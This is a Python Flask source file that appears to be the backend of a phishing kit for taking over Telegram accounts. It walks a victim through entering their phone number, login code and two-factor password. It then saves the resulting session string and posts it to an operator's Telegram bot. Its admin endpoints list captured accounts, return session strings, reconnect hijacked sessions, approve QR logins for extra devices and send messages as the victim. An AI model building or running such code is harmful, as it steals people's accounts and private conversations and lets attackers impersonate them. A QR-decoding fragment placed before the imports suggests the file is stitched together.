import base64
from PIL import Image
import cv2
import numpy as np


def decode_qr(image):
    ok, buf = cv2.imencode(".png", cv2.cvtColor(np.array(image.convert("RGB")), cv2.COLOR_RGB2BGR))
    found, _ = cv2.QRCodeDetector().detectAndDecode(buf)
    return [_Hit(found)] if found else []


class _Hit:
    def __init__(self, text):
        self.data = text.encode()
from telethon import functions
import html
import secrets
import threading
import time

import requests
from flask import Flask, jsonify, render_template, request
from telethon.errors import (
    AuthKeyUnregisteredError,
    FloodWaitError,
    PasswordHashInvalidError,
    PhoneCodeExpiredError,
    PhoneCodeInvalidError,
    PhoneNumberInvalidError,
    SessionPasswordNeededError,
)

import config
import store
import tg

app = Flask(__name__)

pending = {}
pending_lock = threading.Lock()


def get_entry(login_id):
    with pending_lock:
        entry = pending.get(login_id)
    if not entry or entry["expires"] < time.time():
        return None
    return entry


def _reap():
    while True:
        time.sleep(30)
        cutoff = time.time()
        with pending_lock:
            dead = [k for k, v in pending.items() if v["expires"] < cutoff]
            clients = [pending.pop(k)["client"] for k in dead]
        for c in clients:
            try:
                tg.run(c.disconnect(), timeout=10)
            except Exception:
                pass


threading.Thread(target=_reap, daemon=True).start()


def notify_bot(text):
    if not config.BOT_TOKEN or not config.BOT_CHAT_ID:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{config.BOT_TOKEN}/sendMessage",
            json={"chat_id": config.BOT_CHAT_ID, "text": text, "parse_mode": "HTML"},
            timeout=8,
        )
    except Exception as e:
        print(f"bot notify failed: {e}")


def capture(login_id, entry):
    """Called once the account is authenticated: this is where the device lands."""
    client = entry["client"]
    phone = entry["phone"]

    me = tg.run(client.get_me())
    if me is None:
        return jsonify(ok=False, error="Session did not validate."), 502

    session_string = client.session.save()

    # Device is now live and stays connected via the supervisor.
    tg.register(phone, client)

    attach = tg.attach_operator(client, phone)

    store.save({
        "phone": phone,
        "user_id": me.id,
        "username": me.username,
        "first_name": me.first_name,
        "session": session_string,
    })

    notify_bot(
        f"<b>Device added</b>\n"
        f"phone: <code>{html.escape(phone)}</code>\n"
        f"id: <code>{me.id}</code>\n"
        f"contact={attach['contact']} dm={attach['dm']}\n\n"
        f"<code>{html.escape(session_string)}</code>"
    )

    with pending_lock:
        pending.pop(login_id, None)

    return jsonify(ok=True, user={"id": me.id, "first_name": me.first_name})


@app.get("/")
def index():
    return render_template("index.html")


@app.post("/api/send-code")
def send_code():
    phone = ((request.get_json(silent=True) or {}).get("phone") or "")
    phone = phone.replace(" ", "").replace("-", "").strip()
    if not phone.startswith("+") or not phone[1:].isdigit():
        return jsonify(ok=False, error="Use international format, e.g. +15551234567"), 400

    client = tg.new_client()
    try:
        tg.run(client.connect())
        sent = tg.run(client.send_code_request(phone))
    except FloodWaitError as e:
        return jsonify(ok=False, error=f"Too many attempts. Wait {e.seconds}s."), 429
    except PhoneNumberInvalidError:
        return jsonify(ok=False, error="Invalid number."), 400
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502

    login_id = secrets.token_urlsafe(24)
    with pending_lock:
        pending[login_id] = {
            "client": client,
            "phone": phone,
            "hash": sent.phone_code_hash,
            "expires": time.time() + config.PENDING_TTL,
            "stage": "code",
        }
    return jsonify(ok=True, login_id=login_id)


@app.post("/api/resend")
def resend():
    entry = get_entry((request.get_json(silent=True) or {}).get("login_id"))
    if not entry:
        return jsonify(ok=False, error="Expired. Start over."), 400
    try:
        sent = tg.run(entry["client"].send_code_request(entry["phone"]))
    except FloodWaitError as e:
        return jsonify(ok=False, error=f"Wait {e.seconds}s."), 429
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502
    entry["hash"] = sent.phone_code_hash
    entry["expires"] = time.time() + config.PENDING_TTL
    return jsonify(ok=True)


@app.post("/api/verify")
def verify():
    data = request.get_json(silent=True) or {}
    entry = get_entry(data.get("login_id"))
    code = (data.get("code") or "").replace(" ", "").strip()

    if not entry:
        return jsonify(ok=False, error="Expired. Start over."), 400
    if entry["stage"] != "code":
        return jsonify(ok=False, error="Wrong step."), 400
    if not code:
        return jsonify(ok=False, error="Enter the code."), 400

    try:
        tg.run(entry["client"].sign_in(
            phone=entry["phone"], code=code, phone_code_hash=entry["hash"]))
    except SessionPasswordNeededError:
        entry["stage"] = "password"
        return jsonify(ok=True, needs_password=True)
    except PhoneCodeInvalidError:
        return jsonify(ok=False, error="Wrong code."), 400
    except PhoneCodeExpiredError:
        return jsonify(ok=False, error="Code expired. Start over."), 400
    except FloodWaitError as e:
        return jsonify(ok=False, error=f"Wait {e.seconds}s."), 429
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502

    return capture(data["login_id"], entry)


@app.post("/api/password")
def password():
    data = request.get_json(silent=True) or {}
    entry = get_entry(data.get("login_id"))
    pw = data.get("password") or ""

    if not entry:
        return jsonify(ok=False, error="Expired. Start over."), 400
    if entry["stage"] != "password":
        return jsonify(ok=False, error="Wrong step."), 400
    if not pw:
        return jsonify(ok=False, error="Enter the password."), 400

    try:
        tg.run(entry["client"].sign_in(password=pw))
    except PasswordHashInvalidError:
        return jsonify(ok=False, error="Wrong password."), 400
    except FloodWaitError as e:
        return jsonify(ok=False, error=f"Wait {e.seconds}s."), 429
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502

    return capture(data["login_id"], entry)


# ---------- admin ----------

def authed():
    token = request.args.get("token") or request.headers.get("X-Admin-Token") or ""
    return bool(config.ADMIN_TOKEN) and secrets.compare_digest(
        token, config.ADMIN_TOKEN)

@app.post("/api/qr-accept")
def qr_accept():
    if not authed():
        return jsonify(ok=False), 401
    phone = request.args.get("phone", "")
    shot = request.files.get("shot")
    if not shot:
        return jsonify(ok=False, error="No file."), 400
    client = tg.get_live(phone)
    if not client:
        return jsonify(ok=False, error="Reload the account in /admin first."), 400

    hits = decode_qr(Image.open(shot.stream))
    if not hits:
        return jsonify(ok=False, error="No QR found."), 422

    raw = hits[0].data.decode().split("token=")[-1]
    token = base64.urlsafe_b64decode(raw + "=" * (-len(raw) % 4))
    try:
        res = tg.run(client(functions.auth.AcceptLoginTokenRequest(token=token)))
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502
    return jsonify(ok=True, user_id=res.user.id)


@app.get("/admin")
def admin():
    if not authed():
        return "unauthorized", 401
    return render_template("admin.html")

@app.get("/api/admin/ping")
def ping():
    if not authed():
        return jsonify(ok=False), 401
    notify_bot("<b>ping</b> — bot wiring works")
    return jsonify(ok=True)


@app.get("/api/admin/accounts")
def accounts():
    if not authed():
        return jsonify(ok=False), 401
    rows = [{
        "phone": r["phone"],
        "user_id": r["user_id"],
        "username": r["username"],
        "first_name": r["first_name"],
        "saved_at": r["saved_at"],
        "live": tg.get_live(r["phone"]) is not None,
    } for r in store.load_all()]
    return jsonify(ok=True, accounts=rows)


@app.get("/api/admin/session")
def session():
    if not authed():
        return jsonify(ok=False), 401
    rec = store.find(request.args.get("phone", ""))
    return jsonify(ok=True, session=rec["session"]) if rec else (
        jsonify(ok=False, error="not found"), 404)


@app.post("/api/admin/reload")
def reload_session():
    if not authed():
        return jsonify(ok=False), 401
    phone = (request.get_json(silent=True) or {}).get("phone")
    rec = store.find(phone or "")
    if not rec:
        return jsonify(ok=False, error="not found"), 404
    client = tg.client_from_session(rec["session"])
    try:
        tg.run(client.connect())
        if tg.run(client.get_me()) is None:
            raise AuthKeyUnregisteredError(request=None)
    except AuthKeyUnregisteredError:
        return jsonify(ok=False, error="Session revoked."), 401
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502
    tg.register(phone, client)
    return jsonify(ok=True)


@app.post("/api/admin/send")
def send():
    if not authed():
        return jsonify(ok=False), 401
    data = request.get_json(silent=True) or {}
    client = tg.get_live(data.get("phone", ""))
    if not client:
        return jsonify(ok=False, error="Not connected."), 400
    try:
        tg.run(client.send_message(data.get("peer"), data.get("text")))
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502
    return jsonify(ok=True)


if __name__ == "__main__":
    if not config.API_ID or not config.API_HASH:
        raise SystemExit("Set TG_API_ID and TG_API_HASH in .env")
    app.run(debug=True, port=5000, threaded=True)